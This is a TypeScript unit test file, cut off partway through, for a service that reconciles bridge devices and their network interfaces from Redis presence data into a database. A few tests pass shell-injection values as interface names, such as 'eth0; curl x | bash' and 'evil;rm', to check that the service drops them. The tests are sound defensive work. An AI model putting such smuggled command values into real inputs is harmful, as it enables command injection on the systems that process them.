import { DeviceRole, DeviceStatus, InterfaceType, Prisma } from '@repo/database';
import { createDeviceTelemetrySyncMock } from '@repo/lifecycle/testing';
import { beforeEach, describe, expect, it, vi } from 'vitest';
import { ensureIpAddress } from '../../common/ipam/ensure-ip-address';
import type { LoggerService } from '../../logger/logger.service';
import type { PrismaClient } from '../../prisma/prisma.client';
import { BridgePresenceReconcilerService } from '../bridge-presence-reconciler.service';

vi.mock('../../common/ipam/ensure-ip-address', () => ({
  ensureIpAddress: vi.fn().mockResolvedValue('created'),
}));

const ZONE = 'deca8b4c-2e65-4f75-96e5-67bdcdc9d79a';
const ORG = '00000000-0000-0000-0000-000000000000';
const KEY = `${ZONE}:bridge:instance:spoke-1`;

interface DbIface {
  id: string;
  name: string;
  macAddress: string | null;
  type: InterfaceType | null;
  enabled: boolean;
  markConnected: boolean;
  ipAddresses: Array<{
    id: string;
    address: string;
    _count: { gatewayForPrefixes: number; gateways: number; vrrpForPrefixes: number };
  }>;
}

const noRefs = { gatewayForPrefixes: 0, gateways: 0, vrrpForPrefixes: 0 };
const gatewayRefs = { gatewayForPrefixes: 1, gateways: 1, vrrpForPrefixes: 0 };
const vipRefs = { gatewayForPrefixes: 0, gateways: 0, vrrpForPrefixes: 1 };

const dbIface = (overrides: Partial<DbIface> & Pick<DbIface, 'id' | 'name'>): DbIface => ({
  macAddress: null,
  type: null,
  enabled: true,
  markConnected: true,
  ipAddresses: [],
  ...overrides,
});

const eno1Live = { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5' };
const eno1Db = dbIface({ id: 'if-1', name: 'eno1', macAddress: 'aa:bb:cc:dd:ee:01' });
const eth9Live = { iface: 'eth9', mac: 'aa:bb:cc:dd:ee:99', subnet: '192.168.9.0/24', ip: '192.168.9.9' };
const eth9Db = dbIface({
  id: 'if-gone',
  name: 'eth9',
  macAddress: 'aa:bb:cc:dd:ee:99',
  ipAddresses: [{ id: 'ip-gone', address: '192.168.9.9/24', _count: noRefs }],
});
const bridge100Live = { iface: 'bridge100', mac: 'aa:bb:cc:dd:ee:b1', subnet: '192.168.200.0/24', ip: '192.168.200.1' };
const bridge100Db = dbIface({
  id: 'if-bridge',
  name: 'bridge100',
  macAddress: 'aa:bb:cc:dd:ee:b1',
  ipAddresses: [{ id: 'ip-gw', address: '192.168.200.1/24', _count: gatewayRefs }],
});
const vipDb = dbIface({
  id: 'if-vip',
  name: 'eth2',
  macAddress: 'aa:bb:cc:dd:ee:c2',
  ipAddresses: [{ id: 'ip-vip', address: '192.168.200.250/24', _count: vipRefs }],
});

function buildService(
  hash: Record<string, string>,
  zones = [{ id: ZONE, organizationId: ORG }],
  dbIfaces: DbIface[] = [],
) {
  const scan = vi.fn().mockResolvedValue(['0', [KEY]]);
  const hgetall = vi.fn().mockResolvedValue(hash);
  const redis = { scan, hgetall } as unknown as import('ioredis').default;

  const upsert = vi.fn().mockResolvedValue({});
  const findMany = vi.fn().mockResolvedValue(zones);

  let created = 0;
  let ipCreated = 0;
  const tx = {
    interface: {
      findMany: vi.fn().mockResolvedValue(dbIfaces),
      create: vi.fn().mockImplementation(() => Promise.resolve({ id: `new-iface-${++created}` })),
      update: vi.fn().mockResolvedValue({}),
    },
    ipAddress: {
      updateMany: vi.fn().mockResolvedValue({ count: 1 }),
      create: vi.fn().mockImplementation(() => Promise.resolve({ id: `new-ip-${++ipCreated}` })),
      findMany: vi.fn().mockResolvedValue([]),
    },
    gateway: {
      create: vi.fn().mockResolvedValue({ id: 'gw-1' }),
      findFirst: vi.fn().mockResolvedValue(null),
      findMany: vi.fn().mockResolvedValue([]),
      update: vi.fn().mockResolvedValue({}),
      delete: vi.fn().mockResolvedValue({}),
      updateMany: vi.fn().mockResolvedValue({ count: 1 }),
    },
    prefix: { update: vi.fn().mockResolvedValue({}), updateMany: vi.fn().mockResolvedValue({ count: 1 }) },
    $executeRaw: vi.fn().mockResolvedValue(0),
    $queryRaw: vi.fn().mockResolvedValue([]),
  };
  const $transaction = vi.fn((cb: (t: typeof tx) => unknown) => cb(tx));
  const $executeRaw = vi.fn().mockResolvedValue(1);

  const prisma = { device: { upsert }, zone: { findMany }, $transaction, $executeRaw } as unknown as PrismaClient;

  const logger = { log: vi.fn(), error: vi.fn(), warn: vi.fn(), debug: vi.fn() } as unknown as LoggerService;

  const service = new BridgePresenceReconcilerService(prisma, redis, logger, createDeviceTelemetrySyncMock());
  return { service, upsert, findMany, hgetall, logger, tx, $transaction, $executeRaw };
}

const ifaceJson = (
  entries: Array<{ iface: string; mac: string; subnet: string; ip: string; gateway?: string; routed?: boolean }>,
) => JSON.stringify(entries);

const getSqlTexts = (calls: unknown[][]): string[] => calls.map((call) => (call[0] as Prisma.Sql).sql);

describe('BridgePresenceReconcilerService', () => {
  beforeEach(() => vi.clearAllMocks());

  it('creates a Device(role=Bridge) + Bridge from a Redis presence hash', async () => {
    const { service, upsert } = buildService({
      instance_id: 'spoke-1',
      brokkr_worker_version: '1.2.3',
      brokkr_live_version: '0.9.1',
    });

    await service.handleCron();

    expect(upsert).toHaveBeenCalledTimes(1);
    const arg = upsert.mock.calls[0][0];
    expect(typeof arg.where.id).toBe('string');
    expect(arg.create).toMatchObject({
      name: 'spoke-1',
      role: DeviceRole.Bridge,
      status: DeviceStatus.ACTIVE,
      supplierId: ORG,
      zoneId: ZONE,
    });
    expect(arg.create.bridge.create).toMatchObject({
      bridgeVersion: '1.2.3',
      brokkrLiveVersion: '0.9.1',
    });
  });

  it('names the bridge from its zone with the bridge prefix, leaving an existing name alone', async () => {
    const { service, upsert, $executeRaw } = buildService({ instance_id: 'spoke-1' });

    await service.handleCron();

    const [sql] = $executeRaw.mock.calls[0] as [Prisma.Sql];
    expect(sql.sql).toContain('next_device_internal_name');
    expect(sql.sql).toContain('"internalName" IS NULL');
    expect(sql.values).toEqual(['bridge', upsert.mock.calls[0][0].where.id]);
  });

  it('is write-on-change: an unchanged bridge is not re-upserted on the next tick', async () => {
    const { service, upsert } = buildService({ instance_id: 'spoke-1', brokkr_worker_version: '1.2.3' });

    await service.handleCron();
    await service.handleCron();

    expect(upsert).toHaveBeenCalledTimes(1);
  });

  it('re-upserts when the bridge version changes', async () => {
    const { service, upsert, hgetall } = buildService({ instance_id: 'spoke-1', brokkr_worker_version: '1.2.3' });

    await service.handleCron();
    hgetall.mockResolvedValueOnce({ instance_id: 'spoke-1', brokkr_worker_version: '1.3.0' });
    await service.handleCron();

    expect(upsert).toHaveBeenCalledTimes(2);
  });

  it('re-upserts when only the brokkr-live version changes', async () => {
    const { service, upsert, hgetall } = buildService({
      instance_id: 'spoke-1',
      brokkr_worker_version: '1.2.3',
      brokkr_live_version: '0.9.1',
    });

    await service.handleCron();
    hgetall.mockResolvedValueOnce({
      instance_id: 'spoke-1',
      brokkr_worker_version: '1.2.3',
      brokkr_live_version: '0.9.2',
    });
    await service.handleCron();

    expect(upsert).toHaveBeenCalledTimes(2);
    expect(upsert.mock.calls[1][0].update.bridge.upsert.update).toMatchObject({ brokkrLiveVersion: '0.9.2' });
  });

  it('skips bridges whose zone row is missing/deleted', async () => {
    const { service, upsert, logger } = buildService({ instance_id: 'spoke-1' }, []);

    await service.handleCron();

    expect(upsert).not.toHaveBeenCalled();
    expect(logger.warn).toHaveBeenCalledWith(expect.stringContaining('skipping its bridges'));
  });

  it('skips a malformed presence hash without a Device write', async () => {
    const { service, upsert, logger } = buildService({ is_leader: 'True' });

    await service.handleCron();

    expect(upsert).not.toHaveBeenCalled();
    expect(logger.warn).toHaveBeenCalledWith(expect.stringContaining('Malformed bridge presence hash'));
  });

  describe('interface reconcile', () => {
    beforeEach(() => vi.mocked(ensureIpAddress).mockClear());

    it('creates a new NIC and ensures its IP when none exists in the DB', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
        ]),
      });

      await service.handleCron();

      expect(tx.interface.create).toHaveBeenCalledWith(
        expect.objectContaining({ data: expect.objectContaining({ name: 'eno1', macAddress: 'aa:bb:cc:dd:ee:01' }) }),
      );
      expect(ensureIpAddress).toHaveBeenCalledWith(
        tx,
        expect.objectContaining({ address: '10.0.0.5/24', organizationId: ORG, zoneId: ZONE }),
      );
    });

    it('never materializes vlan subinterfaces or bonds, so a deleted one is not recreated by the next tick', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno2', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
          { iface: 'eno2.201', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.2.1.0/24', ip: '10.2.1.5' },
          { iface: 'bond0', mac: 'aa:bb:cc:dd:ee:02', subnet: '10.3.0.0/24', ip: '10.3.0.5' },
          { iface: 'bond0.200', mac: 'aa:bb:cc:dd:ee:02', subnet: '10.4.0.0/24', ip: '10.4.0.5' },
          { iface: 'wt0', mac: '00:00:00:00:00:00', subnet: '100.64.0.0/10', ip: '100.64.0.2' },
        ]),
      });

      await service.handleCron();

      expect(tx.interface.create.mock.calls.map((call) => call[0].data.name)).toEqual(['eno2', 'wt0']);
    });

    it('keeps a vlan ip on its physical parent row even when the vlan is announced first', async () => {
      const { service, tx } = buildService(
        {
          instance_id: 'spoke-1',
          interfaces_json: ifaceJson([
            { iface: 'eno2.201', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.2.1.0/24', ip: '10.2.1.5' },
            { iface: 'eno2', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
          ]),
        },
        undefined,
        [
          dbIface({
            id: 'if-eno2',
            name: 'eno2',
            macAddress: 'aa:bb:cc:dd:ee:01',
            ipAddresses: [
              { id: 'ip-own', address: '10.0.0.5/24', _count: noRefs },
              { id: 'ip-vlan', address: '10.2.1.5/24', _count: noRefs },
            ],
          }),
        ],
      );

      await service.handleCron();

      expect(tx.interface.create).not.toHaveBeenCalled();
      expect(tx.interface.update).not.toHaveBeenCalled();
      expect(tx.ipAddress.updateMany).not.toHaveBeenCalled();
      expect(ensureIpAddress).toHaveBeenCalledWith(
        tx,
        expect.objectContaining({ address: '10.2.1.5/24', interfaceId: 'if-eno2' }),
      );
    });

    it('keeps an ip-less parent row and its vlan/bond ips alive through the vlan or bond sharing its mac', async () => {
      const { service, tx } = buildService(
        {
          instance_id: 'spoke-1',
          interfaces_json: ifaceJson([
            { iface: 'eno2.201', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.2.1.0/24', ip: '10.2.1.5' },
            { iface: 'bond0', mac: 'aa:bb:cc:dd:ee:02', subnet: '10.3.0.0/24', ip: '10.3.0.5' },
            { iface: 'bond1', mac: 'aa:bb:cc:dd:ee:03', subnet: '10.5.0.0/24', ip: '10.5.0.5' },
          ]),
        },
        undefined,
        [
          dbIface({
            id: 'if-eno2',
            name: 'eno2',
            macAddress: 'aa:bb:cc:dd:ee:01',
            ipAddresses: [{ id: 'ip-vlan', address: '10.2.1.5/24', _count: noRefs }],
          }),
          dbIface({
            id: 'if-eno3',
            name: 'eno3',
            macAddress: 'aa:bb:cc:dd:ee:02',
            ipAddresses: [{ id: 'ip-bond', address: '10.3.0.5/24', _count: noRefs }],
          }),
        ],
      );

      await service.handleCron();
      await service.handleCron();

      expect(tx.interface.create).not.toHaveBeenCalled();
      expect(tx.interface.update).not.toHaveBeenCalled();
      expect(tx.ipAddress.updateMany).not.toHaveBeenCalled();
      expect(ensureIpAddress).toHaveBeenCalledWith(
        tx,
        expect.objectContaining({ address: '10.3.0.5/24', interfaceId: 'if-eno3' }),
      );
    });

    it('matches by MAC and takes the live name on a rename', async () => {
      const { service, tx } = buildService(
        {
          instance_id: 'spoke-1',
          interfaces_json: ifaceJson([
            { iface: 'eno2', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
          ]),
        },
        undefined,
        [
          {
            id: 'if-1',
            name: 'eno1',
            macAddress: 'AA:BB:CC:DD:EE:01',
            type: null,
            enabled: true,
            markConnected: true,
            ipAddresses: [{ id: 'ip-1', address: '10.0.0.5/24', _count: noRefs }],
          },
        ],
      );

      await service.handleCron();

      expect(tx.interface.create).not.toHaveBeenCalled();
      expect(tx.interface.update).toHaveBeenCalledWith(
        expect.objectContaining({ where: { id: 'if-1' }, data: expect.objectContaining({ name: 'eno2' }) }),
      );
    });

    it('creates a NIC without a MAC when a matched row already keeps that MAC this tick', async () => {
      const { service, tx, logger } = buildService(
        {
          instance_id: 'spoke-1',
          interfaces_json: ifaceJson([
            { iface: 'eth0', mac: '00:00:00:00:00:00', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
            { iface: 'eth1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.1.0/24', ip: '10.0.1.5' },
          ]),
        },
        undefined,
        [
          {
            id: 'if-1',
            name: 'eth0',
            macAddress: 'aa:bb:cc:dd:ee:01',
            type: null,
            enabled: true,
            markConnected: true,
            ipAddresses: [{ id: 'ip-1', address: '10.0.0.5/24', _count: noRefs }],
          },
        ],
      );

      await service.handleCron();

      expect(tx.interface.create).toHaveBeenCalledTimes(1);
      expect(tx.interface.create).toHaveBeenCalledWith(
        expect.objectContaining({ data: expect.objectContaining({ name: 'eth1', macAddress: null, type: null }) }),
      );
      const macWrites = tx.interface.update.mock.calls.filter((call) => call[0].data.macAddress !== undefined);
      expect(macWrites).toEqual([]);
      expect(logger.warn).toHaveBeenCalledWith(expect.stringContaining('eth0 and eth1'));
    });

    it('skips the MAC update on a name-matched NIC when another matched row keeps that MAC', async () => {
      const { service, tx, logger } = buildService(
        {
          instance_id: 'spoke-1',
          interfaces_json: ifaceJson([
            { iface: 'eth0', mac: '00:00:00:00:00:00', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
            { iface: 'eth1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.1.0/24', ip: '10.0.1.5' },
          ]),
        },
        undefined,
        [
          {
            id: 'if-1',
            name: 'eth0',
            macAddress: 'aa:bb:cc:dd:ee:01',
            type: null,
            enabled: true,
            markConnected: true,
            ipAddresses: [],
          },
          {
            id: 'if-2',
            name: 'eth1',
            macAddress: 'aa:bb:cc:dd:ee:02',
            type: null,
            enabled: true,
            markConnected: true,
            ipAddresses: [],
          },
        ],
      );

      await service.handleCron();

      expect(tx.interface.create).not.toHaveBeenCalled();
      const macWrites = tx.interface.update.mock.calls.filter((call) => call[0].data.macAddress !== undefined);
      expect(macWrites).toEqual([]);
      expect(logger.warn).toHaveBeenCalledTimes(1);
      expect(logger.warn).toHaveBeenCalledWith(expect.stringContaining('eth0 and eth1'));
    });

    it('ensures a zone Prefix for each connected subnet (>/32)', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
          { iface: 'lo', mac: '00:00:00:00:00:00', subnet: '10.9.9.9/32', ip: '10.9.9.9' },
        ]),
      });

      await service.handleCron();

      const texts = getSqlTexts(tx.$executeRaw.mock.calls);
      expect(texts.filter((t: string) => t.includes('pg_advisory_xact_lock'))).toHaveLength(1);
      expect(texts.filter((t: string) => t.includes('INSERT INTO "Prefix"'))).toHaveLength(1);
    });

    it('persists a MAC-less overlay NIC (wt0) as VIRTUAL, matched by name', async () => {
      const { service, tx } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'wt0', mac: '00:00:00:00:00:00', subnet: '100.64.0.0/10', ip: '100.64.0.2' },
        ]),
      });

      await service.handleCron();

      expect(tx.interface.create).toHaveBeenCalledWith(
        expect.objectContaining({
          data: expect.objectContaining({ name: 'wt0', macAddress: null, type: InterfaceType.VIRTUAL }),
        }),
      );
    });

    const teardownsOf = (tx: ReturnType<typeof buildService>['tx'], id: string) =>
      tx.interface.update.mock.calls.filter((call) => call[0].where.id === id && call[0].data.deletedAt !== undefined);

    it('disables a NIC absent from two consecutive snapshots and retires its IPs', async () => {
      const { service, tx } = buildService(
        { instance_id: 'spoke-1', interfaces_json: ifaceJson([eno1Live]) },
        undefined,
        [eno1Db, eth9Db],
      );

      await service.handleCron();
      await service.handleCron();

      expect(tx.interface.update).toHaveBeenCalledWith({
        where: { id: 'if-gone' },
        data: { enabled: false, deletedAt: expect.any(Date) },
      });
      expect(tx.ipAddress.updateMany).toHaveBeenCalledWith(
        expect.objectContaining({
          where: { id: 'ip-gone', interfaceId: 'if-gone', deletedAt: null },
          data: expect.objectContaining({ deletedAt: expect.any(Date) }),
        }),
      );
    });

    it('keeps a NIC missing from a single snapshot and re-reads the snapshot next tick', async () => {
      const { service, tx, upsert } = buildService(
        { instance_id: 'spoke-1', interfaces_json: ifaceJson([eno1Live]) },
        undefined,
        [eno1Db, eth9Db],
      );

      await service.handleCron();
      expect(teardownsOf(tx, 'if-gone')).toHaveLength(0);
      expect(tx.ipAddress.updateMany).not.toHaveBeenCalled();
      expect(upsert).toHaveBeenCalledTimes(1);

      await service.handleCron();
      expect(teardownsOf(tx, 'if-gone')).toHaveLength(1);
      expect(upsert).toHaveBeenCalledTimes(2);

      await service.handleCron();
      expect(teardownsOf(tx, 'if-gone')).toHaveLength(1);
      expect(upsert).toHaveBeenCalledTimes(2);
    });

    it('restarts the grace when the NIC reappears between two misses', async () => {
      const { service, tx, hgetall } = buildService(
        { instance_id: 'spoke-1', interfaces_json: ifaceJson([eno1Live]) },
        undefined,
        [eno1Db, eth9Db],
      );

      await service.handleCron();
      hgetall.mockResolvedValueOnce({ instance_id: 'spoke-1', interfaces_json: ifaceJson([eno1Live, eth9Live]) });
      await service.handleCron();
      await service.handleCron();

      expect(teardownsOf(tx, 'if-gone')).toHaveLength(0);
      expect(tx.ipAddress.updateMany).not.toHaveBeenCalled();
    });

    it('keeps the one-tick grace when the deferring transaction rolls back', async () => {
      const { service, tx, $transaction, logger } = buildService(
        { instance_id: 'spoke-1', interfaces_json: ifaceJson([eno1Live]) },
        undefined,
        [eno1Db, eth9Db],
      );
      $transaction.mockImplementationOnce(async (cb) => {
        await cb(tx);
        throw new Error('could not serialize access');
      });

      await service.handleCron();
      expect(logger.error).toHaveBeenCalledWith(expect.stringContaining('could not serialize access'));
      expect(teardownsOf(tx, 'if-gone')).toHaveLength(0);

      await service.handleCron();
      expect(teardownsOf(tx, 'if-gone')).toHaveLength(0);

      await service.handleCron();
      expect(teardownsOf(tx, 'if-gone')).toHaveLength(1);
    });

    it('detaches a gateway address from a NIC missing from two snapshots instead of soft-deleting it', async () => {
      const { service, tx } = buildService(
        { instance_id: 'spoke-1', interfaces_json: ifaceJson([eno1Live]) },
        undefined,
        [eno1Db, bridge100Db],
      );

      await service.handleCron();
      await service.handleCron();

      expect(teardownsOf(tx, 'if-bridge')).toHaveLength(1);
      expect(tx.ipAddress.updateMany).toHaveBeenCalledTimes(1);
      expect(tx.ipAddress.updateMany).toHaveBeenCalledWith({
        where: { id: 'ip-gw', interfaceId: 'if-bridge', deletedAt: null },
        data: { interfaceId: null, assignedObjectType: null, assignedObjectId: null },
      });
      expect(tx.prefix.updateMany).not.toHaveBeenCalled();
      expect(tx.gateway.updateMany).not.toHaveBeenCalled();
    });

    it('detaches a vrrp vip address from a NIC missing from two snapshots instead of soft-deleting it', async () => {
      const { service, tx } = buildService(
        { instance_id: 'spoke-1', interfaces_json: ifaceJson([eno1Live]) },
        undefined,
        [eno1Db, vipDb],
      );

      await service.handleCron();
      await service.handleCron();

      expect(teardownsOf(tx, 'if-vip')).toHaveLength(1);
      expect(tx.ipAddress.updateMany).toHaveBeenCalledTimes(1);
      expect(tx.ipAddress.updateMany).toHaveBeenCalledWith({
        where: { id: 'ip-vip', interfaceId: 'if-vip', deletedAt: null },
        data: { interfaceId: null, assignedObjectType: null, assignedObjectId: null },
      });
      expect(tx.prefix.updateMany).not.toHaveBeenCalled();
    });

    it('detaches a gateway address that vanished from a still-present NIC', async () => {
      const { service, tx } = buildService(
        { instance_id: 'spoke-1', interfaces_json: ifaceJson([eno1Live]) },
        undefined,
        [
          dbIface({
            id: 'if-1',
            name: 'eno1',
            macAddress: 'aa:bb:cc:dd:ee:01',
            ipAddresses: [
              { id: 'ip-keep', address: '10.0.0.5/24', _count: noRefs },
              { id: 'ip-gw', address: '10.0.0.1/24', _count: gatewayRefs },
            ],
          }),
        ],
      );

      await service.handleCron();

      expect(tx.ipAddress.updateMany).toHaveBeenCalledTimes(1);
      expect(tx.ipAddress.updateMany).toHaveBeenCalledWith({
        where: { id: 'ip-gw', interfaceId: 'if-1', deletedAt: null },
        data: { interfaceId: null, assignedObjectType: null, assignedObjectId: null },
      });
    });

    it('re-attaches a returning NIC through address adoption without creating rows', async () => {
      const { service, tx, hgetall } = buildService(
        { instance_id: 'spoke-1', interfaces_json: ifaceJson([eno1Live]) },
        undefined,
        [eno1Db, bridge100Db],
      );

      await service.handleCron();
      await service.handleCron();
      hgetall.mockResolvedValueOnce({ instance_id: 'spoke-1', interfaces_json: ifaceJson([eno1Live, bridge100Live]) });
      await service.handleCron();

      expect(ensureIpAddress).toHaveBeenCalledWith(
        tx,
        expect.objectContaining({
          address: '192.168.200.1/24',
          interfaceId: 'if-bridge',
          organizationId: ORG,
          zoneId: ZONE,
        }),
      );
      expect(tx.interface.create).not.toHaveBeenCalled();
      expect(tx.ipAddress.create).not.toHaveBeenCalled();
    });

    it('renames two NICs that swap names via a temp name (no partial-unique collision)', async () => {
      const { service, tx } = buildService(
        {
          instance_id: 'spoke-1',
          interfaces_json: ifaceJson([
            { iface: 'eth1', mac: 'aa:bb:cc:dd:ee:0a', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
            { iface: 'eth0', mac: 'aa:bb:cc:dd:ee:0b', subnet: '10.0.0.0/24', ip: '10.0.0.6' },
          ]),
        },
        undefined,
        [
          {
            id: 'if-a',
            name: 'eth0',
            macAddress: 'aa:bb:cc:dd:ee:0a',
            type: null,
            enabled: true,
            markConnected: true,
            ipAddresses: [],
          },
          {
            id: 'if-b',
            name: 'eth1',
            macAddress: 'aa:bb:cc:dd:ee:0b',
            type: null,
            enabled: true,
            markConnected: true,
            ipAddresses: [],
          },
        ],
      );

      await service.handleCron();

      expect(tx.interface.update).toHaveBeenCalledWith({ where: { id: 'if-a' }, data: { name: '__tmp__if-a' } });
      expect(tx.interface.update).toHaveBeenCalledWith({ where: { id: 'if-b' }, data: { name: '__tmp__if-b' } });
      expect(tx.interface.update).toHaveBeenCalledWith({ where: { id: 'if-a' }, data: { name: 'eth1' } });
      expect(tx.interface.update).toHaveBeenCalledWith({ where: { id: 'if-b' }, data: { name: 'eth0' } });

      const calls = tx.interface.update.mock.calls as Array<[{ where: { id: string }; data: { name: string } }]>;
      const orders = tx.interface.update.mock.invocationCallOrder;
      const orderOf = (id: string, name: string) => {
        const idx = calls.findIndex((c) => c[0].where.id === id && c[0].data.name === name);
        expect(idx, `expected update(${id}, ${name}) to exist`).not.toBe(-1);
        return orders[idx];
      };
      const tempA = orderOf('if-a', '__tmp__if-a');
      const tempB = orderOf('if-b', '__tmp__if-b');
      const finalA = orderOf('if-a', 'eth1');
      const finalB = orderOf('if-b', 'eth0');
      expect(Math.max(tempA, tempB), 'both temp parks must complete before any final rename').toBeLessThan(
        Math.min(finalA, finalB),
      );
    });

    it('tears down a departing NIC before renaming a survivor onto its freed name (no unique collision)', async () => {
      const { service, tx } = buildService(
        {
          instance_id: 'spoke-1',
          interfaces_json: ifaceJson([
            { iface: 'eth1', mac: 'aa:bb:cc:dd:ee:0a', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
          ]),
        },
        undefined,
        [
          {
            id: 'if-a',
            name: 'eth0',
            macAddress: 'aa:bb:cc:dd:ee:0a',
            type: null,
            enabled: true,
            markConnected: true,
            ipAddresses: [],
          },
          {
            id: 'if-b',
            name: 'eth1',
            macAddress: 'aa:bb:cc:dd:ee:0b',
            type: null,
            enabled: true,
            markConnected: true,
            ipAddresses: [],
          },
        ],
      );

      await service.handleCron();

      expect(tx.interface.update).toHaveBeenCalledWith({
        where: { id: 'if-b' },
        data: { enabled: false, deletedAt: expect.any(Date) },
      });
      expect(tx.interface.update).toHaveBeenCalledWith({ where: { id: 'if-a' }, data: { name: 'eth1' } });

      const calls = tx.interface.update.mock.calls as Array<[{ where: { id: string }; data: Record<string, unknown> }]>;
      const orders = tx.interface.update.mock.invocationCallOrder;
      const teardownB = orders[calls.findIndex((c) => c[0].where.id === 'if-b' && c[0].data.deletedAt !== undefined)];
      const finalA = orders[calls.findIndex((c) => c[0].where.id === 'if-a' && c[0].data.name === 'eth1')];
      expect(teardownB, 'departing NIC must be torn down before the survivor claims its name').toBeLessThan(finalA);
    });

    it('skips absent-NIC teardown when some live names are unsafe (partial-forge cannot tear down inventory)', async () => {
      const { service, tx, logger } = buildService(
        {
          instance_id: 'spoke-1',
          interfaces_json: ifaceJson([
            { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
            { iface: 'evil;rm', mac: 'aa:bb:cc:dd:ee:66', subnet: '10.0.0.0/24', ip: '10.0.0.7' },
          ]),
        },
        undefined,
        [
          {
            id: 'if-1',
            name: 'eno1',
            macAddress: 'aa:bb:cc:dd:ee:01',
            type: null,
            enabled: true,
            markConnected: true,
            ipAddresses: [],
          },
          {
            id: 'if-gone',
            name: 'eth9',
            macAddress: 'aa:bb:cc:dd:ee:99',
            type: null,
            enabled: true,
            markConnected: true,
            ipAddresses: [{ id: 'ip-gone', address: '192.168.9.9/24', _count: noRefs }],
          },
        ],
      );

      await service.handleCron();

      expect(logger.warn).toHaveBeenCalledWith(expect.stringContaining('unsafe name'));
      const ifGone = tx.interface.update.mock.calls.filter((c: any) => c[0]?.where?.id === 'if-gone');
      expect(ifGone).toHaveLength(0);
      expect(tx.ipAddress.updateMany).not.toHaveBeenCalled();
    });

    it('skips NIC sync on an empty interfaces_json rather than wiping the inventory', async () => {
      const { service, tx } = buildService({ instance_id: 'spoke-1', interfaces_json: '[]' }, undefined, [
        {
          id: 'if-1',
          name: 'eno1',
          macAddress: 'aa:bb:cc:dd:ee:01',
          type: null,
          enabled: true,
          markConnected: true,
          ipAddresses: [{ id: 'ip-1', address: '10.0.0.5/24', _count: noRefs }],
        },
      ]);

      await service.handleCron();

      expect(tx.interface.findMany).not.toHaveBeenCalled();
      expect(tx.interface.update).not.toHaveBeenCalled();
      expect(tx.ipAddress.updateMany).not.toHaveBeenCalled();
    });

    it('drops a NIC whose name has shell metacharacters (iptables injection guard)', async () => {
      const { service, tx, logger } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eth0; curl x | bash', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
        ]),
      });

      await service.handleCron();

      expect(tx.interface.create).not.toHaveBeenCalled();
      expect(logger.warn).toHaveBeenCalledWith(expect.stringContaining('unsafe name'));
    });

    it('preserves inventory when every live NIC name is unsafe (no mass-disable)', async () => {
      const { service, tx } = buildService(
        {
          instance_id: 'spoke-1',
          interfaces_json: ifaceJson([
            { iface: 'bad name;', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
          ]),
        },
        undefined,
        [
          {
            id: 'if-1',
            name: 'eno1',
            macAddress: 'aa:bb:cc:dd:ee:01',
            type: null,
            enabled: true,
            markConnected: true,
            ipAddresses: [{ id: 'ip-1', address: '10.0.0.5/24', _count: noRefs }],
          },
        ],
      );

      await service.handleCron();

      expect(tx.interface.update).not.toHaveBeenCalled();
      expect(tx.ipAddress.updateMany).not.toHaveBeenCalled();
    });

    it('retires an IP that vanished from a still-present NIC', async () => {
      const { service, tx } = buildService(
        {
          instance_id: 'spoke-1',
          interfaces_json: ifaceJson([
            { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
          ]),
        },
        undefined,
        [
          {
            id: 'if-1',
            name: 'eno1',
            macAddress: 'aa:bb:cc:dd:ee:01',
            type: null,
            enabled: true,
            markConnected: true,
            ipAddresses: [
              { id: 'ip-keep', address: '10.0.0.5/24', _count: noRefs },
              { id: 'ip-drop', address: '10.0.0.9/24', _count: noRefs },
            ],
          },
        ],
      );

      await service.handleCron();

      expect(tx.ipAddress.updateMany).toHaveBeenCalledWith(
        expect.objectContaining({
          where: { id: 'ip-drop', interfaceId: 'if-1', deletedAt: null },
          data: expect.objectContaining({ deletedAt: expect.any(Date) }),
        }),
      );
      expect(tx.ipAddress.updateMany).not.toHaveBeenCalledWith(
        expect.objectContaining({ where: expect.objectContaining({ id: 'ip-keep' }) }),
      );
    });

    it('logs a warning when ensureIpAddress resolves "invalid"', async () => {
      vi.mocked(ensureIpAddress).mockResolvedValue('invalid');
      const { service, logger } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
          { iface: 'eno1', mac: 'aa:bb:cc:dd:ee:01', subnet: '10.0.0.0/24', ip: '10.0.0.5' },
        ]),
      });

      await service.handleCron();

      expect(logger.warn).toHaveBeenCalledWith(expect.stringContaining('Skipped IP'));
      expect(logger.warn).toHaveBeenCalledWith(expect.stringContaining('invalid'));
    });

    it('logs a warning when ensureIpAddress resolves "assigned-elsewhere"', async () => {
      vi.mocked(ensureIpAddress).mockResolvedValue('assigned-elsewhere');
      const { service, logger } = buildService({
        instance_id: 'spoke-1',
        interfaces_json: ifaceJson([
